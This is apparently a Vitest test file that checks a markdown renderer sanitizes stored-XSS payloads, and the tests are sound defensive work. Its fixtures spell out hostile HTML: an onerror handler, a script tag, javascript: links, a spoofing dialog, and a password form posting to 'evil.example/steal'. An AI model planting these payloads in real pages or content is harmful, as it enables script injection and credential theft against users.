// @vitest-environment jsdom
/**
 * Stored-XSS pins for the task-detail markdown renderer (task da1209f5;
 * same safety-floor class as review a2b2f742 F2). Task descriptions are
 * stored agent-writable content, so renderTaskMarkdown's output must end
 * with the shared DOMPurify pass — with the file-link rewrite still working.
 */
import { describe, expect, test } from 'vitest';

import { renderTaskMarkdown } from './renderTaskMarkdown';

describe('renderTaskMarkdown sanitization', () => {
  test('event-handler, script and javascript:-URL payloads are stripped', () => {
    const html = renderTaskMarkdown(
      '# Heading\n\n<img src=x onerror="alert(1)">\n\n<script>alert(2)</script>\n\n[bad](javascript:alert(3))\n\n**benign bold**',
    );
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('<script');
    expect(html).not.toContain('javascript:');
    // Benign Markdown still renders.
    expect(html).toContain('<h1');
    expect(html).toContain('<strong>benign bold</strong>');
  });

  test('the file-link rewrite survives sanitization (data-file-link preserved)', () => {
    const html = renderTaskMarkdown('[spec](docs/spec.md)');
    expect(html).toContain('data-file-link="docs/spec.md"');
    expect(html).toContain('href="#"');
  });

  test('navigable http links stay ordinary anchors', () => {
    const html = renderTaskMarkdown('[site](https://example.test/page)');
    expect(html).toContain('href="https://example.test/page"');
    expect(html).not.toContain('data-file-link');
  });

  test('a javascript: href cannot ride through the file-link rewrite', () => {
    // Not browser-navigable -> rewritten to href="#" + data-file-link; even
    // if a future rewrite change let it through, the sanitizer runs LAST.
    const html = renderTaskMarkdown('[x](javascript:alert(1))');
    expect(html).not.toContain('href="javascript:');
    expect(html).not.toContain('javascript:alert');
  });

  test('empty input renders empty output', () => {
    expect(renderTaskMarkdown('')).toBe('');
  });

  test('drops form, action, form controls, dialog, and style while keeping safe table expand & file links (V-23)', () => {
    const md = [
      '<form action="https://evil.example/steal" method="post">',
      '  <input type="password" name="secret">',
      '  <select><option>opt</option></select>',
      '  <textarea>txt</textarea>',
      '  <button type="submit">Send</button>',
      '</form>',
      '<button type="button" class="scroll-table-expand" data-scroll-table-expand="">Expand table</button>',
      '<dialog open style="position:fixed;inset:0">Spoof dialog</dialog>',
      '<p style="color:red"><a href="docs/spec.md" formaction="https://evil.example" action="https://evil.example">spec</a></p>',
      '',
      '| A | B |',
      '|---|---|',
      '| 1 | 2 |',
    ].join('\n');

    const html = renderTaskMarkdown(md);
    const tpl = document.createElement('template');
    tpl.innerHTML = html;
    const root = tpl.content;

    expect(root.querySelector('form, input, select, option, textarea, dialog')).toBeNull();
    const buttons = root.querySelectorAll('button');
    expect(buttons).toHaveLength(1);
    expect(buttons[0].textContent).toBe('Expand table');
    expect(html).not.toContain('data-scroll-table-expand-token');
    expect(html).not.toContain('>Send<');

    const link = root.querySelector('a');
    expect(link?.getAttribute('data-file-link')).toBe('docs/spec.md');
    expect(link?.getAttribute('action')).toBeNull();
    expect(link?.getAttribute('formaction')).toBeNull();
    expect(root.querySelector('p')?.getAttribute('style')).toBeNull();
  });
});
